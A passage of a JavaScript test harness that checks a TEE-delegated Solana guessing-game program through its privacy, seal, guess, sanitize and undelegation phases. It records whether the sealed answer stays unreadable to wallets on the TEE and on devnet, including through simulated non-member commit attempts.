      sessionLamports: after.session.lamports,
      sessionRentMinimum: rentSession,
      sessionSurplusLamports: after.session.lamports - rentSession,
      sessionImageIsOpenAndEmpty: after.session.dataHex === openImage.toString("hex"),
      vaultOwnerProgram: after.vault.owner,
      vaultAuthority: after.vault.tokenAuthority,
      vaultDelegate: after.vault.tokenDelegate,
      vaultAmount: after.vault.tokenAmount,
      creatorTokens: after.creatorAta.tokenAmount,
      recordAuthority: after.delegationRecord.recordAuthority,
      recordOwner: after.delegationRecord.recordOwner,
    },
    pass: initRow.ok
      && !before.challenge.exists
      && !before.session.exists
      && !before.vault.exists
      && before.creatorAta.tokenAmount === PRIZE.toString()
      && after.challenge.owner === PROGRAM_ID.toBase58()
      && after.challenge.challenge.status === 1
      && after.challenge.challenge.winner === DEFAULT_KEY
      && after.session.owner === DELEGATION_PROGRAM.toBase58()
      && after.session.dataLength === SESSION_LENGTH
      && after.session.lamports - rentSession === 4096
      && after.session.dataHex === openImage.toString("hex")
      && after.vault.owner === TOKEN_PROGRAM.toBase58()
      && after.vault.tokenAuthority === state.addresses.vaultAuthority
      && after.vault.tokenDelegate === null
      && after.vault.tokenAmount === PRIZE.toString()
      && after.creatorAta.tokenAmount === "0"
      && after.delegationRecord.recordAuthority === TEE_VALIDATOR.toBase58()
      && after.delegationRecord.recordOwner === PROGRAM_ID.toBase58(),
  };
  report.phases.setup = { finishedAt: new Date().toISOString() };
  flush();
  console.log("A_atomic_init", report.tests.A_atomic_init.pass ? "PASS" : "FAIL");
}

function hidden(read, names) {
  return names.every((name) => read.readers[name] && read.readers[name].visible === false);
}

const WALLET_READERS = ["bare", "observer", "creator", "playerA", "playerB", "playerC", "playerD", "deployer"];

async function privacy() {
  const w = wallets();
  const list = await readers(w);
  const { decoy } = markers();
  const version = await rpc(TEE, "getVersion", []);
  const identity = await rpc(TEE, "getIdentity", []);
  report.tee = { url: TEE, version: version?.result, identity: identity?.result?.identity };
  report.tee.integrity = await teeIntegrity();

  const before = await readAll("B0 session before any permission", list, sessionKey(), true);
  await readAll("B0 permission before any permission", list, permissionKey(), true);

  const sealNoPermission = await teeSend(
    "B1 seal (decoy) before a permission account exists",
    list.creator, w.creator, [sealIx(w.creator.publicKey, decoy)], "PermissionMissing",
  );
  const initByPlayer = await teeSend(
    "B2 init_permission by player A",
    list.playerA, w.playerA, [permissionIx("init_permission", w.playerA.publicKey)], "NotCreator",
  );
  const init = await teeSend(
    "B3 init_permission by creator",
    list.creator, w.creator, [permissionIx("init_permission", w.creator.publicKey)], "ok",
  );
  const publicRead = await readAll("B3 session after init_permission (public)", list, sessionKey(), true);
  const publicPermission = await readAll("B3 permission after init_permission (public)", list, permissionKey(), true);
  const sealWhilePublic = await teeSend(
    "B4 seal (decoy) while the permission is public",
    list.creator, w.creator, [sealIx(w.creator.publicKey, decoy)], "PermissionNotPrivate",
  );
  const privateByPlayer = await teeSend(
    "B5 set_private by player A",
    list.playerA, w.playerA, [permissionIx("set_private", w.playerA.publicKey)], "NotCreator",
  );
  const setPrivate = await teeSend(
    "B6 set_private by creator",
    list.creator, w.creator, [permissionIx("set_private", w.creator.publicKey)], "ok",
  );
  await sleep(1500);
  const privateRead = await readAll("B6 session after set_private", list, sessionKey(), true);
  const privatePermission = await readAll("B6 permission after set_private", list, permissionKey(), true);
  state.signatures = {
    ...state.signatures,
    initPermission: init.signature,
    setPrivate: setPrivate.signature,
  };

  report.tests.B_privacy = {
    expected: "permission created public, then private with an empty member list; no wallet reader can fetch Session afterwards",
    sealBeforePermission: sealNoPermission.pass,
    initPermissionByPlayerRejected: initByPlayer.pass,
    initPermission: init.pass,
    sealWhilePublicRejected: sealWhilePublic.pass,
    setPrivateByPlayerRejected: privateByPlayer.pass,
    setPrivate: setPrivate.pass,
    visibleBeforePermission: Object.fromEntries(Object.entries(before.readers).map(([name, row]) => [name, row.visible])),
    visibleWhilePublic: Object.fromEntries(Object.entries(publicRead.readers).map(([name, row]) => [name, row.visible])),
    visibleAfterPrivate: Object.fromEntries(Object.entries(privateRead.readers).map(([name, row]) => [name, row.visible])),
    permissionVisibleWhilePublic: Object.fromEntries(Object.entries(publicPermission.readers).map(([name, row]) => [name, row.visible])),
    permissionVisibleAfterPrivate: Object.fromEntries(Object.entries(privatePermission.readers).map(([name, row]) => [name, row.visible])),
    programKeyReaderSeesSession: privateRead.readers.programKey ? privateRead.readers.programKey.visible : null,
    pass: sealNoPermission.pass
      && initByPlayer.pass
      && init.pass
      && sealWhilePublic.pass
      && privateByPlayer.pass
      && setPrivate.pass
      && hidden(privateRead, WALLET_READERS),
  };
  report.phases.privacy = { finishedAt: new Date().toISOString() };
  flush();
  console.log("B_privacy", report.tests.B_privacy.pass ? "PASS" : "FAIL", JSON.stringify(report.tests.B_privacy.visibleAfterPrivate));
}

/** What `getSignaturesForAddress(session)` returns on the TEE to each reader. */
async function captureTeeHistory(label, list) {
  const rows = {};
  for (const [name, entry] of Object.entries(list)) {
    const response = await rpc(entry.url, "getSignaturesForAddress", [sessionKey().toBase58(), { limit: 100 }]);
    rows[name] = response?.error
      ? { error: clean(response.error.message || JSON.stringify(response.error)).slice(0, 200) }
      : {
        count: (response?.result || []).length,
        entries: (response?.result || []).map((item) => ({ signature: item.signature, slot: item.slot, err: item.err ?? null })),
      };
  }
  report.teeSignaturesForSession = report.teeSignaturesForSession || {};
  report.teeSignaturesForSession[label] = rows;
  flush();
  console.log("HIST", label, Object.entries(rows).map(([name, row]) => `${name}=${row.count ?? "err"}`).join(" "));
  return rows;
}

async function teeIntegrity() {
  // The SDK function returns nothing on success and throws on failure.
  try {
    await sdk.verifyTeeRpcIntegrity(TEE);
    return { ok: true, threw: false, measurementPinned: false, at: new Date().toISOString() };
  } catch (error) {
    return { ok: false, threw: true, message: clean(error?.message || error).slice(0, 300), at: new Date().toISOString() };
  }
}

async function seal() {
  const w = wallets();
  const list = await readers(w);
  const { answer, decoy } = markers();
  report.tee.integrityPrivacyPhaseNote = "The privacy phase stored ok=false because the harness coerced the SDK function's undefined return value to false. No error was thrown in that call. The value below is the corrected check, taken before sealing.";
  report.tee.integrityBeforeSeal = await teeIntegrity();
  flush();
  if (!report.tee.integrityBeforeSeal.ok) throw new Error("TEE quote verification failed; not sealing");
  const byPlayer = await teeSend(
    "C1 seal (decoy) by player A",
    list.playerA, w.playerA, [sealIx(w.playerA.publicKey, decoy)], "NotCreator",
  );
  const zero = await teeSend(
    "C2 seal with an all-zero value",
    list.creator, w.creator, [sealIx(w.creator.publicKey, Buffer.alloc(32))], "ZeroValue",
  );
  const sealed = await teeSend(
    "C3 seal answer marker by creator",
    list.creator, w.creator, [sealIx(w.creator.publicKey, answer)], "ok",
  );
  await sleep(1500);
  const again = await teeSend(
    "C4 seal (decoy) a second time",
    list.creator, w.creator, [sealIx(w.creator.publicKey, decoy)], "AlreadySealed",
  );
  const unsetPrivate = await teeSend(
    "C5 set_private after the answer is sealed",
    list.creator, w.creator, [permissionIx("set_private", w.creator.publicKey)], "AlreadySealed",
  );
  state.signatures = { ...state.signatures, seal: sealed.signature };
  flush();

  const teeRead = await readAll("C session after seal", list, sessionKey(), true);
  const teePermission = await readAll("C permission after seal", list, permissionKey(), true);
  const l1 = await l1View("after_seal");
  const teeTx = sealed.signature ? await inspectAll("C3 seal", list, sealed.signature) : null;
  const l1Tx = sealed.signature
    ? await rpc(DEVNET, "getTransaction", [sealed.signature, { encoding: "json", commitment: "confirmed", maxSupportedTransactionVersion: 1 }])
    : null;
  const teeHistory = {};
  for (const [name, entry] of Object.entries(list)) {
    const response = await rpc(entry.url, "getSignaturesForAddress", [sessionKey().toBase58(), { limit: 50 }]);
    teeHistory[name] = response?.error
      ? { error: clean(response.error.message || JSON.stringify(response.error)).slice(0, 200) }
      : { count: (response?.result || []).length, signatures: (response?.result || []).map((entry2) => entry2.signature) };
  }
  report.teeSignaturesForSession = report.teeSignaturesForSession || {};
  report.teeSignaturesForSession.afterSeal = teeHistory;

  const markerSeenByWallet = WALLET_READERS.some((name) => teeRead.readers[name]?.contains?.answer);
  const txMarkerSeen = teeTx
    ? Object.fromEntries(Object.entries(teeTx.readers).map(([name, row]) => [name, row.found ? row.contains.answer : false]))
    : null;
  report.tests.C_seal = {
    expected: "creator seals once on the TEE; the marker is not readable by any wallet reader on the TEE or on devnet",
    sealByPlayerRejected: byPlayer.pass,
    zeroValueRejected: zero.pass,
    sealed: sealed.pass,
    signature: sealed.signature,
    secondSealRejected: again.pass,
    setPrivateAfterSealRejected: unsetPrivate.pass,
    sessionVisibleOnTee: Object.fromEntries(Object.entries(teeRead.readers).map(([name, row]) => [name, row.visible])),
    permissionVisibleOnTee: Object.fromEntries(Object.entries(teePermission.readers).map(([name, row]) => [name, row.visible])),
    markerInTeeAccountRead: Object.fromEntries(Object.entries(teeRead.readers).map(([name, row]) => [name, Boolean(row.contains?.answer)])),
    sealTransactionFetchable: teeTx ? Object.fromEntries(Object.entries(teeTx.readers).map(([name, row]) => [name, row.found])) : null,
    markerInFetchedSealTransaction: txMarkerSeen,
    sealSignatureOnDevnet: l1Tx?.result ? "found" : "not found",
    l1SessionOwner: l1.session.owner,
    l1SessionContainsMarker: l1.session.contains?.answer,
    l1DelegationAccountsContainMarker: [l1.delegationRecord, l1.delegationMetadata, l1.commitState, l1.commitRecord, l1.undelegateBuffer]
      .some((row) => row.exists && row.contains?.answer),
    pass: byPlayer.pass
      && zero.pass
      && sealed.pass
      && again.pass
      && !markerSeenByWallet
      && hidden(teeRead, WALLET_READERS)
      && !l1Tx?.result
      && l1.session.contains?.answer === false
      && !WALLET_READERS.filter((name) => name !== "creator").some((name) => txMarkerSeen?.[name]),
  };
  report.phases.seal = { finishedAt: new Date().toISOString() };
  flush();
  console.log("C_seal", report.tests.C_seal.pass ? "PASS" : "FAIL", JSON.stringify(report.tests.C_seal.sealTransactionFetchable));
}

async function guess() {
  const w = wallets();
  const list = await readers(w);
  const { answer, wrong, decoy } = markers();

  const creatorGuess = await teeSend(
    "D1 creator submits the answer as a guess",
    list.creator, w.creator, [guessIx(w.creator.publicKey, answer)], "CreatorCannotPlay",
  );
  const zeroGuess = await teeSend(
    "D2 player D submits an all-zero guess",
    list.playerD, w.playerD, [guessIx(w.playerD.publicKey, Buffer.alloc(32))], "ZeroValue",
  );
  const wrongGuess = await teeSend(
    "D3 player A submits the wrong-guess marker",
    list.playerA, w.playerA, [guessIx(w.playerA.publicKey, wrong)], "ok",
  );
  await sleep(1500);
  const repeat = await teeSend(
    "D4 player A submits a second guess (decoy)",
    list.playerA, w.playerA, [guessIx(w.playerA.publicKey, decoy)], "AlreadyAttempted",
  );
  const sanitizeEarly = await teeSend(
    "D5 sanitize before any winner",
    list.playerA, w.playerA, [sanitizeIx(w.playerA.publicKey)], "NoWinner",
  );

  // Observation only. Nothing here lands. Player D never lands a guess in this phase.
  const simWrong = await teeSimulate(
    "D6 simulate a wrong guess as player D (not sent)",
    list.playerD, w.playerD, [guessIx(w.playerD.publicKey, decoy)],
  );
  const simRight = await teeSimulate(
    "D6 simulate the correct guess as player D (not sent)",
    list.playerD, w.playerD, [guessIx(w.playerD.publicKey, answer)],
  );
  const simCommit = await teeSimulate(
    "D7 simulate a direct Magic-program commit of the unsanitized session as player D (not sent)",
    list.playerD, w.playerD, [sdk.createCommitInstruction(w.playerD.publicKey, [sessionKey()])],
  );
  const simCommitUndelegate = await teeSimulate(
    "D7 simulate a direct Magic-program commit-and-undelegate of the unsanitized session as player D (not sent)",
    list.playerD, w.playerD, [sdk.createCommitAndUndelegateInstruction(w.playerD.publicKey, [sessionKey()])],
  );

  const rightGuess = await teeSend(
    "D8 player B submits the answer marker",
    list.playerB, w.playerB, [guessIx(w.playerB.publicKey, answer)], "ok",
  );
  await sleep(1500);
  const undelegateEarly = await teeSend(
    "D9 undelegate while the answer is still stored",
    list.playerA, w.playerA, [undelegateIx(w.playerA.publicKey)], "SessionNotSettled",
  );
  const lateGuess = await teeSend(
    "D10 player C submits the answer marker after a winner exists",
    list.playerC, w.playerC, [guessIx(w.playerC.publicKey, answer)], "ok",
  );
  await sleep(1500);
  state.signatures = {
    ...state.signatures,
    wrongGuess: wrongGuess.signature,
    rightGuess: rightGuess.signature,
    lateGuess: lateGuess.signature,
  };
  flush();

  await captureTeeHistory("afterGuesses", list);
  const teeRead = await readAll("D session after guesses", list, sessionKey(), true);
  const l1 = await l1View("after_guesses");
  const inspections = {};
  const devnetLookups = {};
  for (const [name, signature] of [["creatorGuess", creatorGuess.signature], ["wrongGuess", wrongGuess.signature], ["rightGuess", rightGuess.signature], ["lateGuess", lateGuess.signature]]) {
    if (!signature) continue;
    inspections[name] = await inspectAll(`D ${name}`, list, signature);
    const response = await rpc(DEVNET, "getTransaction", [signature, { encoding: "json", commitment: "confirmed", maxSupportedTransactionVersion: 1 }]);
    devnetLookups[name] = response?.result ? "found" : "not found";
  }
  const nonSubmitterSeesGuessData = Object.entries(inspections).some(([name, row]) => {
    const submitter = { creatorGuess: "creator", wrongGuess: "playerA", rightGuess: "playerB", lateGuess: "playerC" }[name];
    return Object.entries(row.readers).some(([readerName, entry]) =>
      readerName !== submitter && readerName !== "programKey" && entry.found && (entry.contains.answer || entry.contains.wrong));
  });

  report.tests.D_guesses = {
    expected: "A's wrong guess and B's matching guess land; the creator, a repeat, and a zero guess are rejected; nothing is publicly readable",
    note: "Session is unreadable while private, so the winner is confirmed from the settled L1 image in phase G.",
    creatorGuessRejected: creatorGuess.pass,
    zeroGuessRejected: zeroGuess.pass,
    wrongGuessLanded: wrongGuess.pass,
    repeatGuessRejected: repeat.pass,
    sanitizeBeforeWinnerRejected: sanitizeEarly.pass,
    matchingGuessLanded: rightGuess.pass,
    undelegateBeforeSanitizeRejected: undelegateEarly.pass,
    lateMatchingGuessLanded: lateGuess.pass,
    signatures: {
      wrongGuess: wrongGuess.signature,
      rightGuess: rightGuess.signature,
      lateGuess: lateGuess.signature,
    },
    guessSignaturesOnDevnet: devnetLookups,
    sessionVisibleOnTee: Object.fromEntries(Object.entries(teeRead.readers).map(([name, row]) => [name, row.visible])),
    guessTransactionFetchable: Object.fromEntries(Object.entries(inspections).map(([name, row]) => [
      name,
      Object.fromEntries(Object.entries(row.readers).map(([readerName, entry]) => [readerName, entry.found])),
    ])),
    nonSubmitterSeesGuessData,
    l1SessionOwner: l1.session.owner,
    l1SessionContains: l1.session.contains,
    pass: creatorGuess.pass
      && zeroGuess.pass
      && wrongGuess.pass
      && repeat.pass
      && sanitizeEarly.pass
      && rightGuess.pass
      && undelegateEarly.pass
      && lateGuess.pass
      && hidden(teeRead, WALLET_READERS)
      && Object.values(devnetLookups).every((value) => value === "not found")
      && !nonSubmitterSeesGuessData
      && l1.session.contains?.answer === false
      && l1.session.contains?.wrong === false,
  };
  report.observations = report.observations || {};
  report.observations.simulationAsNonMember = {
    note: "Not a pass criterion. Records what a wallet that never lands a guess learns from simulateTransaction.",
    wrong: { err: simWrong.err, unitsConsumed: simWrong.unitsConsumed, logs: simWrong.logs, rpcError: simWrong.rpcError },
    correct: { err: simRight.err, unitsConsumed: simRight.unitsConsumed, logs: simRight.logs, rpcError: simRight.rpcError },
    distinguishable: JSON.stringify([simWrong.err, simWrong.unitsConsumed, simWrong.logs, simWrong.rpcError])
      !== JSON.stringify([simRight.err, simRight.unitsConsumed, simRight.logs, simRight.rpcError]),
  };
  report.observations.directMagicCommitSimulation = {
    note: "Not sent. Simulation of a wallet calling the Magic program directly for the unsanitized session.",
    commit: { err: simCommit.err, logs: simCommit.logs, rpcError: simCommit.rpcError },
    commitAndUndelegate: { err: simCommitUndelegate.err, logs: simCommitUndelegate.logs, rpcError: simCommitUndelegate.rpcError },
  };
  report.phases.guess = { finishedAt: new Date().toISOString() };
  flush();
  console.log("D_guesses", report.tests.D_guesses.pass ? "PASS" : "FAIL");
}

async function sanitize() {
  const w = wallets();
  const list = await readers(w);
  const { decoy } = markers();
  const sanitized = await teeSend(
    "E1 sanitize sent by player B (not the creator)",
    list.playerB, w.playerB, [sanitizeIx(w.playerB.publicKey)], "ok",
  );
  await sleep(2000);
  const again = await teeSend(
    "E2 sanitize a second time",
    list.playerA, w.playerA, [sanitizeIx(w.playerA.publicKey)], "SessionNotOpen",
  );
  const guessAfter = await teeSend(
    "E3 player D submits a guess (decoy) after sanitize",
    list.playerD, w.playerD, [guessIx(w.playerD.publicKey, decoy)], "SessionNotOpen",
  );
  const sealAfter = await teeSend(
    "E4 creator seals (decoy) after sanitize",
    list.creator, w.creator, [sealIx(w.creator.publicKey, decoy)], "SessionNotOpen",
  );
  state.signatures = { ...state.signatures, sanitize: sanitized.signature };
  flush();
  await captureTeeHistory("afterSanitize", list);
  const teeRead = await readAll("E session after sanitize", list, sessionKey(), true);
  const l1 = await l1View("after_sanitize");
  const teeTx = sanitized.signature ? await inspectAll("E1 sanitize", list, sanitized.signature) : null;
  const l1Tx = sanitized.signature
    ? await rpc(DEVNET, "getTransaction", [sanitized.signature, { encoding: "json", commitment: "confirmed", maxSupportedTransactionVersion: 1 }])
    : null;
  report.tests.E_sanitize = {
    expected: "sanitize confirms alone in its own TEE transaction, sent by a player; later guesses and seals are rejected",
    note: "The wiped bytes cannot be read on the TEE while private. Zero answer, Settled status, and the kept winner are confirmed by the undelegate instruction's raw-byte checks and by the settled L1 image in phase G.",
    sanitized: sanitized.pass,
    signature: sanitized.signature,
    sender: w.playerB.publicKey.toBase58(),
    secondSanitizeRejected: again.pass,
    guessAfterSanitizeRejected: guessAfter.pass,
    sealAfterSanitizeRejected: sealAfter.pass,
    sessionVisibleOnTee: Object.fromEntries(Object.entries(teeRead.readers).map(([name, row]) => [name, row.visible])),
    sanitizeTransactionFetchable: teeTx ? Object.fromEntries(Object.entries(teeTx.readers).map(([name, row]) => [name, row.found])) : null,
    sanitizeSignatureOnDevnet: l1Tx?.result ? "found" : "not found",
    l1SessionOwnerStillDelegated: l1.session.owner === DELEGATION_PROGRAM.toBase58(),
    pass: sanitized.pass && again.pass && guessAfter.pass && sealAfter.pass
      && l1.session.owner === DELEGATION_PROGRAM.toBase58(),
  };
  report.phases.sanitize = { finishedAt: new Date().toISOString() };
  flush();
  console.log("E_sanitize", report.tests.E_sanitize.pass ? "PASS" : "FAIL");
}

async function undelegate() {
  const w = wallets();
  const list = await readers(w);
  const before = await l1View("before_undelegate");

  // Retry case: a signed request that is never sent, followed by a fresh one.
  const dropped = await buildTeeTx(list.playerA, w.playerA, [undelegateIx(w.playerA.publicKey)]);
  state.signatures = { ...state.signatures, undelegateNeverSent: dropped.signature };
  flush();
  await sleep(2500);

  const startedAt = Date.now();
  const sent = await teeSend(
    "F1 undelegate sent by player A (second request; the first was never sent)",
    list.playerA, w.playerA, [undelegateIx(w.playerA.publicKey)], "ok",
  );
  state.signatures = { ...state.signatures, undelegate: sent.signature };
  flush();

  const timeline = [];
  let settled = null;
  const watch = {
    session: sessionKey(),
    commitState: sdk.commitStatePdaFromDelegatedAccount(sessionKey()),
    commitRecord: sdk.commitRecordPdaFromDelegatedAccount(sessionKey()),
    delegationRecord: sdk.delegationRecordPdaFromDelegatedAccount(sessionKey()),
    delegationMetadata: sdk.delegationMetadataPdaFromDelegatedAccount(sessionKey()),
    undelegateBuffer: sdk.undelegateBufferPdaFromDelegatedAccount(sessionKey()),
  };
  const watchKeys = Object.values(watch);
  let previous = "";
  for (let poll = 0; poll < 150 && sent.ok; poll += 1) {
    let infos = null;
    try {
      infos = await devnet.getMultipleAccountsInfo(watchKeys, "confirmed");
    } catch (error) {
      await sleep(2500);
      continue;
    }
    const row = { elapsedMs: Date.now() - startedAt };
    Object.keys(watch).forEach((name, index) => {
      const info = infos[index];
      row[name] = info
        ? {
          owner: info.owner.toBase58(),
          lamports: info.lamports,
          dataLength: info.data.length,
          contains: scanBytes(info.data),
          dataHex: name === "session" ? undefined : info.data.toString("hex"),
        }
        : null;
    });
    const shape = JSON.stringify(Object.fromEntries(Object.keys(watch).map((name) => [name, row[name] ? [row[name].owner, row[name].dataLength, row[name].lamports] : null])));
    if (shape !== previous) {
      timeline.push(row);
      previous = shape;
      console.log("POLL", row.elapsedMs, Object.keys(watch).map((name) => `${name}=${row[name] ? row[name].owner.slice(0, 4) : "none"}`).join(" "));
    }
    if (row.session && row.session.owner === PROGRAM_ID.toBase58()) {
      settled = row;
      break;
    }
    await sleep(2000);
  }
  report.settlementTimeline = timeline;
  const after = await l1View("after_undelegate");
  const droppedOnTee = await rpc(list.playerA.url, "getSignatureStatuses", [[dropped.signature], { searchTransactionHistory: true }]);
  const droppedOnDevnet = await rpc(DEVNET, "getSignatureStatuses", [[dropped.signature], { searchTransactionHistory: true }]);
  const teeTx = sent.signature ? await inspectAll("F1 undelegate", list, sent.signature) : null;
  await captureTeeHistory("afterUndelegation", list);
  const teeRead = await readAll("F session on the TEE after undelegation", list, sessionKey(), true);
  const teePermission = await readAll("F permission on the TEE after undelegation", list, permissionKey(), true);

  report.tests.F_undelegate = {
    expected: "a separate TEE transaction schedules commit and undelegation; L1 ownership returns to the program; the dropped first request does not block it",
    signature: sent.signature,
    sender: w.playerA.publicKey.toBase58(),
    separateFromSanitize: Boolean(sent.signature && state.signatures.sanitize && sent.signature !== state.signatures.sanitize),
    neverSentSignature: dropped.signature,
    neverSentStatusOnTee: droppedOnTee?.result?.value?.[0] ?? null,
    neverSentStatusOnDevnet: droppedOnDevnet?.result?.value?.[0] ?? null,
    ownerBefore: before.session.owner,
    ownerAfter: after.session.owner,
    settledAfterMs: settled ? settled.elapsedMs : null,
    lamportsBefore: before.session.lamports,
    lamportsAfter: after.session.lamports,
    undelegateTransactionFetchable: teeTx ? Object.fromEntries(Object.entries(teeTx.readers).map(([name, row]) => [name, row.found])) : null,
    sessionVisibleOnTeeAfter: Object.fromEntries(Object.entries(teeRead.readers).map(([name, row]) => [name, row.visible])),
    permissionVisibleOnTeeAfter: Object.fromEntries(Object.entries(teePermission.readers).map(([name, row]) => [name, row.visible])),
    pass: sent.pass
      && Boolean(settled)
      && before.session.owner === DELEGATION_PROGRAM.toBase58()
      && after.session.owner === PROGRAM_ID.toBase58()
      && (droppedOnTee?.result?.value?.[0] ?? null) === null
      && (droppedOnDevnet?.result?.value?.[0] ?? null) === null
      && sent.signature !== state.signatures.sanitize,
  };
  report.phases.undelegate = { finishedAt: new Date().toISOString() };
  flush();
  console.log("F_undelegate", report.tests.F_undelegate.pass ? "PASS" : "FAIL", after.session.owner);
}

async function inspect() {
  const w = wallets();
  const { decoy } = markers();
  const final = await l1View("final");
  const expected = sessionImage({
    creator: w.creator.publicKey,
    status: 1,
    winner: w.playerB.publicKey,
    answer: Buffer.alloc(32),
    attempts: [w.playerA.publicKey, w.playerB.publicKey, w.playerC.publicKey],
    bump: state.sessionBump,
  });
  const sessionInfo = await devnet.getAccountInfo(sessionKey(), "confirmed");
  save("l1_session_final.json", {
    address: sessionKey().toBase58(),
    owner: sessionInfo.owner.toBase58(),
    lamports: sessionInfo.lamports,
    dataBase64: sessionInfo.data.toString("base64"),
    dataHex: sessionInfo.data.toString("hex"),
  });
  const decoded = decodeSession(sessionInfo.data);

  // Every L1 transaction that names the session or one of its delegation PDAs.
  const addresses = {
    session: sessionKey(),
    commitState: sdk.commitStatePdaFromDelegatedAccount(sessionKey()),
    commitRecord: sdk.commitRecordPdaFromDelegatedAccount(sessionKey()),
    delegationRecord: sdk.delegationRecordPdaFromDelegatedAccount(sessionKey()),
    delegationMetadata: sdk.delegationMetadataPdaFromDelegatedAccount(sessionKey()),
    undelegateBuffer: sdk.undelegateBufferPdaFromDelegatedAccount(sessionKey()),
    delegateBuffer: sdk.delegateBufferPdaFromDelegatedAccountAndOwnerProgram(sessionKey(), PROGRAM_ID),
  };
  const signatureSources = {};
  for (const [name, pubkey] of Object.entries(addresses)) {
    const response = await rpc(DEVNET, "getSignaturesForAddress", [pubkey.toBase58(), { limit: 100, commitment: "confirmed" }]);
    for (const entry of response?.result || []) {
      signatureSources[entry.signature] = signatureSources[entry.signature] || { slot: entry.slot, err: entry.err, via: [] };
      signatureSources[entry.signature].via.push(name);
    }
    if (response?.error) {
      report.inspectErrors = report.inspectErrors || [];
      report.inspectErrors.push({ name, error: clean(JSON.stringify(response.error)).slice(0, 200) });
    }
  }
  const transactions = [];
  for (const [signature, source] of Object.entries(signatureSources).sort((a, b) => a[1].slot - b[1].slot)) {
    const json = await rpc(DEVNET, "getTransaction", [signature, { encoding: "json", commitment: "confirmed", maxSupportedTransactionVersion: 1 }]);
    const raw = await rpc(DEVNET, "getTransaction", [signature, { encoding: "base64", commitment: "confirmed", maxSupportedTransactionVersion: 1 }]);
    const legacyOnly = await rpc(DEVNET, "getTransaction", [signature, { encoding: "json", commitment: "confirmed" }]);
    const versionZero = await rpc(DEVNET, "getTransaction", [signature, { encoding: "json", commitment: "confirmed", maxSupportedTransactionVersion: 0 }]);
    const result = json?.result;
    const rawBytes = raw?.result?.transaction?.[0] ? Buffer.from(raw.result.transaction[0], "base64") : null;
    const scan = result ? scanTransaction(result) : null;
    const keys = result
      ? [
        ...(result.transaction.message.accountKeys || []),
        ...(result.meta?.loadedAddresses?.writable || []),
        ...(result.meta?.loadedAddresses?.readonly || []),
      ]
      : [];
    const programs = result
      ? Array.from(new Set((result.transaction.message.instructions || []).map((ix) => keys[ix.programIdIndex])))
      : [];
    transactions.push({
      signature,
      slot: source.slot,
      via: source.via,
      isInit: signature === state.signatures.init,
      version: result ? result.version : null,
      fetchedWithMaxVersion1: Boolean(result),
      fetchedWithMaxVersion0: Boolean(versionZero?.result),
      fetchedWithoutMaxVersion: Boolean(legacyOnly?.result),
      errorWithMaxVersion0: versionZero?.error ? clean(versionZero.error.message).slice(0, 160) : null,
      errorWithoutMaxVersion: legacyOnly?.error ? clean(legacyOnly.error.message).slice(0, 160) : null,
      err: result?.meta?.err ?? null,
      feePayer: keys[0] || null,
      programs,
      instructionCount: result ? result.transaction.message.instructions.length : 0,
      innerInstructionCount: result ? (result.meta?.innerInstructions || []).reduce((sum, group) => sum + group.instructions.length, 0) : 0,
      logs: result?.meta?.logMessages || [],
      rawLength: rawBytes ? rawBytes.length : null,
      containsInJson: scan ? scan.found : null,
      containsInRawBytes: rawBytes ? scanBytes(rawBytes) : null,
      rawContainsFinalSessionImage: rawBytes ? rawBytes.includes(expected) : null,
      rawContainsWinnerKey: rawBytes ? rawBytes.includes(w.playerB.publicKey.toBuffer()) : null,
      jsonFile: result ? save(`l1_tx_${signature.slice(0, 12)}.json`, result) : null,
      rawFile: raw?.result ? save(`l1_tx_${signature.slice(0, 12)}_raw.json`, raw.result) : null,
    });
  }
  report.l1Transactions = transactions;
  const settlement = transactions.filter((tx) => !tx.isInit);
  const markerOnL1Tx = transactions.some((tx) =>
    tx.containsInJson?.answer || tx.containsInJson?.wrong || tx.containsInRawBytes?.answer || tx.containsInRawBytes?.wrong);
  const callbackError = settlement.some((tx) => JSON.stringify(tx.err || "").includes("Custom") || tx.logs.some((line) => /custom program error: 0x7\b/.test(line)));

  const pdaSurface = {};
  for (const name of ["commitState", "commitRecord", "delegationRecord", "delegationMetadata", "undelegateBuffer", "delegateBuffer"]) {
    pdaSurface[name] = {
      address: final[name].address,
      exists: final[name].exists,
      dataLength: final[name].dataLength,
      contains: final[name].contains ?? null,
    };
  }

  // TEE signatures must not resolve on devnet.
  const teeSignaturesOnDevnet = {};
  for (const [name, signature] of Object.entries(state.signatures)) {
    if (name === "init" || !signature) continue;
    const response = await rpc(DEVNET, "getTransaction", [signature, { encoding: "json", commitment: "confirmed", maxSupportedTransactionVersion: 1 }]);
    teeSignaturesOnDevnet[name] = response?.result ? "found" : "not found";
  }

  // The settled session is program-owned on L1. These calls reach the handler,
  // so a rejection here comes from the Magic-context check, not the owner check.
  const l1Guess = await l1Submit(
    "G L1 submit_guess (decoy) against the settled session",
    w.playerD,
    [guessIx(w.playerD.publicKey, decoy)],
    false,
  );
  const l1Sanitize = await l1Submit(
    "G L1 sanitize against the settled session",
    w.playerD,
    [sanitizeIx(w.playerD.publicKey)],
    false,
  );
  const l1Seal = await l1Submit(
    "G L1 seal_answer (decoy) against the settled session",
    w.creator,
    [sealIx(w.creator.publicKey, decoy)],
    false,
  );
  const afterL1Calls = await l1View("after_l1_gate_calls");
  const gateRejected = (row) => Boolean(row.errorCode?.includes("MagicContextRejected"));

  report.tests.G_final_session = {
    expected: "L1 Session is owned by the program and equals the sanitized image byte for byte",
    owner: sessionInfo.owner.toBase58(),
    lamports: sessionInfo.lamports,
    decoded,
    expectedWinner: w.playerB.publicKey.toBase58(),
    creator: w.creator.publicKey.toBase58(),
    equalsExpectedImage: sessionInfo.data.equals(expected),
    contains: scanBytes(sessionInfo.data),
    pass: sessionInfo.owner.equals(PROGRAM_ID)
      && sessionInfo.data.equals(expected)
      && decoded.status === 1
      && decoded.answerIsZero
      && decoded.winner === w.playerB.publicKey.toBase58()
      && decoded.winner !== w.creator.publicKey.toBase58()
      && decoded.attemptCount === 3
      && !scanBytes(sessionInfo.data).answer
      && !scanBytes(sessionInfo.data).wrong,
  };
  report.tests.G_settlement_surfaces = {
    expected: "no marker in any L1 transaction that names the session or its delegation PDAs, and no callback error",
    transactionCount: transactions.length,
    settlementSignatures: settlement.map((tx) => tx.signature),
    versions: Object.fromEntries(transactions.map((tx) => [tx.signature, tx.version])),
    markerOnL1Transaction: markerOnL1Tx,
    callbackError,
    pdaSurface,
    markerInRemainingPda: Object.values(pdaSurface).some((row) => row.exists && (row.contains?.answer || row.contains?.wrong)),
    teeSignaturesOnDevnet,
    pass: settlement.length > 0
      && !markerOnL1Tx
      && !callbackError
      && settlement.every((tx) => tx.err == null)
